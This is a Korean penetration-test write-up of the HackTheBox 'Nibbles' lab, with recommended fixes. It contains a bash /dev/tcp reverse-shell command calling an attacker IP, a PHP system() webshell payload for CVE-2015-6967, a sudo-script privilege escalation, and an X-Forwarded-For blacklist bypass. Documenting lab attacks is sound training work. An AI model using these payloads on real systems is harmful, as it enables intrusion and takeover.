---
title: HTB_NIBBLES_linux
date: 2026-12-19 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - linux
  - nibbleblog
  - cve-2015-6967
  - arbitrary-file-upload
  - privilege-escalation
toc: true
---


대상 IP: 10.129.153.184
날짜: 2026.12.19

---

## 1.0 Report – High-Level Summary

본 평가는 대상 시스템(10.129.153.184)에 대해 수행한 모의침투로, 웹 서버에서 운영 중인 블로그 소프트웨어의 취약점을 통해 시스템 내부에 접근하고 최종적으로 최고 관리자(root) 권한까지 획득하는 데 성공하였다. 대상 웹 서버에는 이미 지원이 종료된 구버전 블로그 소프트웨어(Nibbleblog 4.0.3)가 설치되어 있었으며, 관리자 계정의 취약한 비밀번호와 파일 업로드 과정의 검증 미비가 결합되어 공격자가 악성 스크립트를 업로드하고 서버에서 임의의 명령을 실행할 수 있었다. 이를 통해 일반 사용자 권한을 확보한 뒤, 관리자 권한으로 실행되도록 설정된 스크립트의 권한 설정 미비를 악용하여 손쉽게 root 권한으로 상승하였다. 결과적으로 공격자는 대상 시스템에 대한 완전한 통제권을 확보하였으며, 이는 인증 우회가 아닌 정상적으로 접근 가능한 서비스의 설정 및 관리 미비에서 비롯되었다.

### 1.1 Report – Recommendations

| 취약점                                        | 조치 방안                                                                  |
| ------------------------------------------ | ---------------------------------------------------------------------- |
| 지원 종료된 구버전 CMS(Nibbleblog 4.0.3) 사용        | 지원이 유지되는 최신 버전으로 교체하거나 서비스를 중단하고, 대체 솔루션 도입을 검토한다.                     |
| 취약한 관리자 비밀번호(admin:nibbles)                | 추측이 불가능한 강력한 비밀번호 정책을 적용하고, 로그인 시도 제한 및 다단계 인증을 도입한다.                  |
| 파일 업로드 검증 미비(CVE-2015-6967)                | 업로드 파일의 확장자·MIME 타입을 검증하고, 업로드 디렉터리에서의 스크립트 실행을 차단한다.                  |
| sudo 스크립트 권한 설정 미비(monitor.sh, 777/사용자 소유) | 스크립트를 root 소유로 변경하고 일반 사용자의 쓰기 권한을 제거하며, 불필요한 NOPASSWD sudo 설정을 재검토한다. |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

```
#빠른 스캔
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.153.184   

#정밀 스캔
nmap -sC -sV -p 22,80 -oN nmap/scan02.txt 10.129.153.184
```

```
#http 확인
curl -i http://10.129.153.184 | tee html/ip_web.txt
```

#### Result

```
#빠른 스캔 결과
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-20 00:27 +0900
Warning: 10.129.153.184 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.129.153.184
Host is up (0.28s latency).
Not shown: 58679 closed tcp ports (reset), 6854 filtered tcp ports (no-response)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

#정밀 스캔 결과
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-20 00:31 +0900
Nmap scan report for 10.129.153.184
Host is up (0.30s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 c4:f8:ad:e8:f8:04:77:de:cf:15:0d:63:0a:18:7e:49 (RSA)
|   256 22:8f:b1:97:bf:0f:17:08:fc:7e:2c:8f:e9:77:3a:48 (ECDSA)
|_  256 e6:ac:27:a3:b5:a9:f1:12:3c:34:a5:5d:5b:eb:3d:e9 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.18 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.51 seconds
```

[http://10.129.153.184/nibbleblog]웹페이지
![](/assets/img/nibbles/02_nibbleblog_web.png)

```
#http 헤더와 본문
  % Total    % Received % Xferd  Average Speed  Time    Time    Time   Current
                                 Dload  Upload  Total   Spent   Left   Speed
100     93 100     93   0      0    120      0                              0
HTTP/1.1 200 OK
Date: Sat, 19 Dec 2026 15:30:03 GMT
Server: Apache/2.4.18 (Ubuntu)
Last-Modified: Thu, 28 Dec 2017 20:19:50 GMT
ETag: "5d-5616c3cf7fa77"
Accept-Ranges: bytes
Content-Length: 93
Vary: Accept-Encoding
Content-Type: text/html

<b>Hello world!</b>

<!-- /nibbleblog/ directory. Nothing interesting here! -->  <--[웹 디렉터리 노출]
```

> 웹페이지 방문 결과 nibbleblog를 사용하여 제작되었다는 것을 알 수 있었으며 curl을 사용하여 헤더와 본문을 확인할 결과 `/nibbleblog`라는 웹 디렉터리가 존재함을 확인하였다.

#### Analysis

| PORT | STATE | SERVICE | VERSION                                                      |
| ---- | ----- | ------- | ------------------------------------------------------------ |
| 22   | open  | ssh     | OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0) |
| 80   | open  | http    | Apache hpptd/2.4.18(Ubuntu)                                  |
22, 80번 포트가 개방되어 있으며 http로 접속하자 웹 페이지를 확인할 수 있었다. `curl`을 사용하여 헤더와 본문을 확인하자 `/nibbleblog`라는 디렉터리를 확인할 수 있었으며 이를 통해 Apache의 `Directory Indexing`기능이 활성화되어 `Directory Listing`이 되어있을 수 있다는 가정 하에 서비스 열거를 진행하였다.

### 2.2 Report – Service Enumeration

#### Execution

```
#http://ip/nibbleblog 웹 디렉터리 열거
ffuf -u http://10.129.153.184/nibbleblog/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404
```

```
#http://ip/nibbleblog/README http 확인
curl -i http://10.129.153.184/nibbleblog/README | tee html/nibbleblog_README.txt
```

```
#취약점 검색
searchsploit nibbleblog
```

#### Result

```
ffuf 결과
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.153.184/nibbleblog/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

.htaccess               [Status: 403, Size: 309, Words: 22, Lines: 12, Duration: 2315ms]
                        [Status: 200, Size: 2987, Words: 116, Lines: 61, Duration: 2315ms]
.htpasswd               [Status: 403, Size: 309, Words: 22, Lines: 12, Duration: 3314ms]
.hta                    [Status: 403, Size: 304, Words: 22, Lines: 12, Duration: 3314ms]
admin                   [Status: 301, Size: 327, Words: 20, Lines: 10, Duration: 204ms]
admin.php               [Status: 200, Size: 1401, Words: 79, Lines: 27, Duration: 225ms]
content                 [Status: 301, Size: 329, Words: 20, Lines: 10, Duration: 214ms]
index.php               [Status: 200, Size: 2987, Words: 116, Lines: 61, Duration: 470ms]
languages               [Status: 301, Size: 331, Words: 20, Lines: 10, Duration: 299ms]
plugins                 [Status: 301, Size: 329, Words: 20, Lines: 10, Duration: 208ms]
README                  [Status: 200, Size: 4628, Words: 589, Lines: 64, Duration: 206ms]
themes                  [Status: 301, Size: 328, Words: 20, Lines: 10, Duration: 224ms]
:: Progress: [4614/4614] :: Job [1/1] :: 128 req/sec :: Duration: [0:00:30] :: Errors: 0 ::
```

[http://ip/nibbleblog]웹 디렉터리 열거 결과

| status | directory list                                 |
| ------ | ---------------------------------------------- |
| 200    | admin.php / index.php / README                 |
| 301    | admin / content / languages / plugins / themes |

```
#http://ip/nibbleblog/README http 헤더와 본문_필요 부분만 일부 발췌
====== Nibbleblog ======
Version: v4.0.3
Codename: Coffee
Release date: 2014-04-01

Site: http://www.nibbleblog.com
Blog: http://blog.nibbleblog.com
Help & Support: http://forum.nibbleblog.com
Documentation: http://docs.nibbleblog.com
```

> README에서 nibbleblog의 버전을 확인할 수 있었다. 

nibbleblog 디렉터리 구조 확인
![](/assets/img/nibbles/04_nibbleblog_directory_structure.png)
> 이미 중단된 구형 프로젝트라 디렉터리 경로를 확인할 수 있는 공식문서는 찾을 수 없었지만 검색으로 디렉터리에 어떤 종류의 데이터가 저장되는지 알 수 있었다. `content/private`에 계정정보가 저장된다는 것을 확인하였다. 

[http://ip/nibbleblog/content/private/users.xml]내용
![](/assets/img/nibbles/05_content_user_page.png)
> username은 admin이고 비밀번호는 없다. blacklist와 fail_count가 있는 것을 보아 비밀번호 입력을 몇차례 틀리면 등록이 되는 것으로 추측된다. 

```
searchsploit 검색결과
------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                   |  Path
------------------------------------------------------------------------------------------------- ---------------------------------
Nibbleblog 3 - Multiple SQL Injections (SQLi)                                                    | php/webapps/35865.txt
Nibbleblog 4.0.3 - Arbitrary File Upload (Metasploit)                                            | php/remote/38489.rb
------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

> searchsploit과 google 검색 결과 버전에 맞는 취약점 CVE-2015-6967을 발견할 수 있었다. 

로그인 성공
![](/assets/img/nibbles/06_login_success.png)
> 확보한 username: admin을 바탕으로 몇가지 비밀번호를 시도하자 로그인이 가능했다. 
> admin:admin, admin:nibbleblog는 실패했지만 admin:nibbles가 성공했다.  
#### Analysis

| VERSION    | EXPLOIT NAME | CVE           | EDB-ID |
| ---------- | ------------ | ------------- | ------ |
| nibbleblog 4.0.3 | 임의 파일 업로드    | CVE-2015-6967 | 38489  |

**CVE-[2015-6967]**
- Description: `My images` 플러그인이 이미지를 업로드 할 때 파일의 확장자나 타입을 검증하지 않고 서버에 저장. 이후 파일은 웹 접근이 가능한 디렉터리 `/content/private/plugins/my_image/image.php`에 저장되고 이미지 파일이 아닌 php 웹셸이나 악성 스크립트를 업로드하면 해당 경로로 http요청을 보내면 서버 권한으로 시스템 명령이 실행된다.
- Prerequisites: Nibbleblog version 4.0.5 미만, 관리자 계정 인증 정보 확보(인증 후 공격)
- Reference: https://www.cve.org/CVERecord?id=CVE-2015-6967, https://www.exploit-db.com/exploits/38489, https://github.com/dix0nym/CVE-2015-6967

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
- Nibbleblog 4.0.3 `My image` 플러그인 임의 파일 업로드 (CVE-2015-6967)

**System Vulnerable:** 
- 10.129.153.184 (Apache 2.4.18 / Ubuntu 상에서 운영되는 Nibbleblog 4.0.3)

**Vulnerability Explanation:** 
- `My image` 플러그인은 업로드되는 파일의 확장자 및 MIME 타입을 검증하지 않아, 인증된 사용자가 PHP 웹셸을 이미지로 위장하여 업로드할 수 있다. 업로드된 파일은 웹에서 접근 가능한 `/content/private/plugins/my_image/` 경로에 저장되며, 해당 파일에 HTTP 요청을 전송하면 웹 서버 실행 권한(nibbler)으로 임의의 시스템 명령이 실행된다.

**Privilege Escalation Vulnerability:** 
- `nibbler` 사용자는 `sudo -l` 확인 결과 `/home/nibbler/personal/stuff/monitor.sh`를 비밀번호 없이(NOPASSWD) root 권한으로 실행할 수 있었다. 그러나 해당 스크립트는 사용자 소유이며 권한이 `777`로 설정되어 있어 일반 사용자가 내용을 자유롭게 수정할 수 있었다. 스크립트 내용을 `/bin/bash`로 덮어쓴 후 sudo로 실행하여 root 셸을 획득하였다.

**Vulnerability Fix:** 
- Nibbleblog를 지원되는 최신 버전으로 교체하거나 서비스를 중단하고, 관리자 계정에 강력한 비밀번호를 적용한다. 업로드 디렉터리에서의 스크립트 실행을 차단하며, `monitor.sh`는 root 소유로 변경하고 일반 사용자의 쓰기 권한을 제거한 뒤 불필요한 NOPASSWD sudo 설정을 재검토한다.

**Severity:** Critical
- 인증 후 원격 코드 실행과 손쉬운 권한 상승이 연계되어 시스템 전체 장악으로 이어진다.

#### 초기 침투 (Initial Access)

[실패한 시도]

`-shell` 옵션으로 의사 셸(pseudo-shell)을 통한 접근을 먼저 시도하였다. 그러나 각 명령이 매 요청마다 독립된 프로세스로 실행되어 `cd` 등 작업 디렉터리 상태가 유지되지 않았고, 연속적인 작업에 제약이 있었다. 이에 `-rce` 옵션으로 리버스 셸 페이로드를 전달하여 완전한 인터랙티브 셸을 확보하는 방식으로 전환하였다.

```
[Exploit 실행 명령어]
python3 nibbleblog_4.0.3.py -t http://10.129.153.184/nibbleblog/admin.php -u admin -p nibbles -shell
```

[성공]

`My image` test.txt파일 업로드 성공
![](/assets/img/nibbles/07_upload_success.png)
> 앞서 확인한 취약점을 바탕으로 먼저 시험삼아 파일 업로드를 수행하였고 성공적으로 업로드가 된 것을 확인했다.

```
#github에서 exploit 다운로드
git clone https://github.com/hadrian3689/nibbleblog_4.0.3.git
```

```
#exploit 실행 및 결과
python3 nibbleblog_4.0.3.py -t http://10.129.153.184/nibbleblog/admin.php -u admin -p nibbles -rce "bash -c 'bash -i >& /dev/tcp/10.10.14.109/4000 0>&1'"
Nibbleblog 4.0.3 File Upload Authenticated Remote Code Execution
Loggin in to http://10.129.153.184/nibbleblog/admin.php
Logged in and was able to upload exploit!
Payload located in http://10.129.153.184/nibbleblog/content/private/plugins/my_image/rse.php

#listening port 4000 실행 및 결과
nc -lvnp 4000                                           
listening on [any] 4000 ...
connect to [10.10.14.109] from (UNKNOWN) [10.129.153.184] 55400
bash: cannot set terminal process group (1364): Inappropriate ioctl for device
bash: no job control in this shell
nibbler@Nibbles:/var/www/html/nibbleblog/content/private/plugins/my_image$
```

> `-rce` 옵션으로 전달한 `bash -c 'bash -i >& /dev/tcp/10.10.14.109/4000 0>&1'`는 대상에서 공격자에게 접속을 걸어오게 하는 리버스 셸 명령어이다. 바깥의 `bash -c`는 실행 셸이 sh일 경우에도 안쪽 구문을 bash로 해석하도록 강제하는 역할을 한다. 안쪽의 `bash -i`는 대화형 셸을 실행하고, bash 전용 기능인 `/dev/tcp/10.10.14.109/4000`을 통해 공격 머신(10.10.14.109)의 4000번 포트로 TCP 연결을 생성한다. `>&`는 표준출력과 표준에러를, `0>&1`은 표준입력을 모두 해당 연결로 연결하여, 셸의 입·출력·에러가 전부 공격자의 리스너로 묶이게 된다. 결과적으로 공격 머신의 `nc` 리스너에서 대상 셸을 직접 조작할 수 있다.

```
#user flag 획득
nibbler@Nibbles:/var/www/html/nibbleblog/content/private/plugins$ cd /home
cd /home
nibbler@Nibbles:/home$ ls
ls
nibbler
nibbler@Nibbles:/home$ cd nibbler
cd nibbler
nibbler@Nibbles:/home/nibbler$ ls
ls
personal.zip  <--[sudo -l 관련 파일]
user.txt
```

```
#user flag
nibbler@Nibbles:/home/nibbler$ cat user.txt
cat user.txt
<user flag 값>
```

#### 권한 상승 (Privilege Escalation)

```
#sudo -l 실행 및 결과
nibbler@Nibbles:/home/nibbler$ sudo -l
sudo -l
Matching Defaults entries for nibbler on Nibbles:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User nibbler may run the following commands on Nibbles:
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh  <--[NOPASSWD임으로 sudo 실행 시 비밀번호 요구하지 않음]
```

```
#unzip 및 파일 권한 확인
nibbler@Nibbles:/home/nibbler$ unzip personal.zip
unzip personal.zip
Archive:  personal.zip
   creating: personal/
   creating: personal/stuff/
  inflating: personal/stuff/monitor.sh  
nibbler@Nibbles:/home/nibbler$ cd personal/stuff
cd personal/stuff
nibbler@Nibbles:/home/nibbler/personal/stuff$ ls -la
ls -la
total 12
drwxr-xr-x 2 nibbler nibbler 4096 Dec 19 17:37 .
drwxr-xr-x 3 nibbler nibbler 4096 Dec 10  2017 ..
-rwxrwxrwx 1 nibbler nibbler 4015 Dec 19 17:37 monitor.sh  <--[권한 777]

#monitor.sh 파일 확인 및 덮어쓰기
nibbler@Nibbles:/home/nibbler/personal/stuff$ cat monitor.sh
cat monitor.sh
                  ####################################################################################################
                  #                                        Tecmint_monitor.sh                                        #
                  # Written for Tecmint.com for the post www.tecmint.com/linux-server-health-monitoring-script/      #
                  # If any bug, report us in the link below                                                          #
                  # Free to use/edit/distribute the code below by                                                    #
                  # giving proper credit to Tecmint.com and Author                                                   #
                  #                                                                                                  #
                  ####################################################################################################
nibbler@Nibbles:/home/nibbler/personal/stuff$ echo '/bin/bash' > /home/nibbler/personal/stuff/monitor.sh
<bin/bash' > /home/nibbler/personal/stuff/monitor.sh                         
nibbler@Nibbles:/home/nibbler/personal/stuff$ cat monitor.sh
cat monitor.sh
/bin/bash
nibbler@Nibbles:/home/nibbler/personal/stuff$ sudo /home/nibbler/personal/stuff/monitor.sh
<er/personal/stuff$ sudo /home/nibbler/personal/stuff/monitor.sh             
whoami
root
cd /root
ls
root.txt
cat root.txt
<root flag 값>
```

> `sudo -l` 결과 `monitor.sh`가 NOPASSWD로 root 실행 가능함을 확인하였다. 해당 스크립트는 원래 `personal.zip` 내부에 압축되어 있었으며, 압축 해제 후 권한을 확인하자 소유자가 `nibbler`이고 권한이 `777`로 설정되어 누구나 수정 가능한 상태였다. 스크립트의 기능 자체(Tecmint 시스템 모니터링 스크립트)는 공격과 무관하며, root 권한으로 실행되는 스크립트를 임의로 수정할 수 있다는 점이 핵심 취약점이다. 이에 스크립트 내용을 `/bin/bash` 한 줄로 덮어쓰고 sudo로 실행하여 root 셸을 획득하였다.

```
#root flag
cat root.txt
<root flag>
```

**Proof:**

![](/assets/img/nibbles/08_user_flag.png)
![](/assets/img/nibbles/09_root_flag.png)

```
#user flag
nibbler@Nibbles:/home/nibbler$ cat user.txt
cat user.txt
<user flag 값>

#root flag
cat root.txt
<root flag 값>
```

### 2.4 Report – House Cleaning

본 침투테스트는 User/Root flag 확보를 목표로 하였으며, 추가적인 지속성(persistence) 확보나 횡적 이동(lateral movement), 신규 계정 생성은 수행하지 않았다.
침투 종료 후 아티팩트 제거는 의도적으로 생략하였다. 본 평가 대상은 스냅샷 리셋을 통해 모든 변경 사항이 초기화되는 격리된 학습용 랩 환경으로, 데이터 보존이나 2차 피해의 우려가 없기 때문이다. 다만 평가 과정에서 생성된 아티팩트(업로드한 웹셸 `rse.php`, `/bin/bash`로 재작성한 `monitor.sh`, 의사 셸이 생성한 `/tmp/scriptname` 등)의 존재는 인지하고 있으며, 실제 운영 환경을 대상으로 한 평가였다면 이들의 잔존이 재침투 경로 및 무결성 훼손 리스크가 됨을 명시한다. 이 경우 RoE(Rules of Engagement)에 따라 업로드 파일과 수정한 스크립트를 원복·제거하고, 로그를 범위에 맞추어 처리하였을 것이다.

---

## Debrief (참고용)

**의사 셸의 한계**: `-shell` 옵션의 의사 셸은 각 명령이 독립 프로세스로 실행되어 상태가 유지되지 않았다. 안정적인 작업을 위해서는 리버스 셸을 통한 완전한 인터랙티브 셸 확보가 필요함을 체감하였다.

### Python 익스플로잇 코드 분석 (nibbleblog_4.0.3.py)

공격의 뼈대가 되는 핵심 구간을 발췌하여 AI와 함께 분석하였다.

**1. 웹셸 페이로드 (14행)**

```python
payload = "<?php echo system($_REQUEST['rse']); ?>"
```

공격의 심장부에 해당한다. `$_REQUEST`는 GET·POST·COOKIE를 모두 받아들여 유연하게 명령을 주입할 수 있고, `system()`은 전달된 OS 명령을 실행한 뒤 그 출력을 그대로 반환한다. 즉 `rse` 파라미터에 어떤 명령이든 넣으면 웹 서버 권한으로 실행되는 범용 웹셸이다.

**2. 인증 및 세션 유지 (15~20행)**

```python
session = requests.Session()
login_data = {'username':..., 'password':..., 'login':''}
session.post(self.target, data=login_data, ...)
```

CVE-2015-6967이 인증 후(authenticated) 취약점인 이유가 여기서 드러난다. `Session()` 객체로 로그인 시 발급된 쿠키를 유지하여, 이후 업로드 요청이 인증된 상태로 전달된다. 관리자 자격증명 확보가 선행 조건인 근거이다.

**3. 파일 업로드 — 취약점의 본체 (22~34행)**

```python
file_content = {'rse':('rse.php', payload, 'application/x-php', ...)}
url_upload = self.target + "?controller=plugins&action=config&plugin=my_image"
```

`my_image` 플러그인의 설정(config) 엔드포인트를 악용한다. 파일명이 `.php`이고 Content-Type이 `application/x-php`임에도 서버가 확장자·타입 검증 없이 저장하는 것이 핵심 결함이다. 이미지 플러그인이 PHP 파일을 그대로 받아들이는 지점이 CVE의 실체이다.

**4. 예측 가능한 업로드 경로 (44행)**

```python
url_shell = self.target.replace("/admin.php","/content/private/plugins/my_image/rse.php")
```

업로드된 파일이 웹에서 직접 접근 가능한 고정 경로에 저장된다는 점을 이용한다. 공격자는 경로를 추측할 필요 없이 바로 웹셸을 호출할 수 있다. 업로드 위치가 공개 디렉터리라는 설계 자체가 취약점을 완성시킨다.

**5. 의사 셸의 무상태성 (46~55행)**

```python
while True:
    cmd = input("RCE: ")
    req_url_rce = requests.post(url_shell, data={'rse':cmd}, ...)
```

`-shell` 모드는 매 입력마다 새로운 단발성 HTTP POST를 전송한다. 요청 간 프로세스가 공유되지 않으므로 `cd` 같은 상태 변경이 다음 명령으로 이어지지 않는다. 앞서 초기 침투에서 겪은 "cd가 적용되지 않는" 현상의 코드 레벨 원인이며, 이 때문에 `-rce`로 리버스 셸을 전달하여 지속적인 셸로 전환하였다.

### Blacklist 회피

본문에서는 다루지 않았지만 본 머신에는 비밀번호를 여러번 틀리면 IP에 기반한 블랙리스트가 작용한다는 것을 알 수 있다. 
![](/assets/img/nibbles/05_content_user_page.png)
이 단락에서는 블랙리스트 처리된 계정을 어떤 방식으로 회피해서 비밀번호에 대한 무차별 대입을 할 수 있는지 확인하도록 하겠다. 

[http://ip/nibbleblog/admin.php]비밀번호 무작위 대입
![](/assets/img/nibbles/10_blacklist_test.png)

블랙리스트 등록
![](/assets/img/nibbles/11_blacklist_tab.png)![](/assets/img/nibbles/12_blacklist_check.png)
[burpsuite]로 접속 후 `xff` 변경, 이후 정상접속
![](/assets/img/nibbles/14_blacklist_xforward_success.png)
> 본 머신은 로그인 실패 시도를 ip로 집계하여 임계치 초과 시 해당 ip를 블랙리스트에 등록한다. 
> 하지만 실제 ip 출발지 `REMOTE_ADDR`이 아닌 변경 가능한 헤더 값 `X-Forwarded-For`로 판단하는 것으로 확인되었다. `xff`는 공격자가 임의로 변경 가능한 값임으로 차단 메커니즘을 무력화할 수 있다.  따라서 다음과 같이 정의할 수 있다.

| 취약점                           | 조치 방안                                   |
| ----------------------------- | --------------------------------------- |
| `xff`값 변경으로 블랙리스트 차단 메커니즘 무력화 | 신뢰할 수 없는 헤더 대신 `REMOTE_ADDR`과 같은 값으로 판단 |

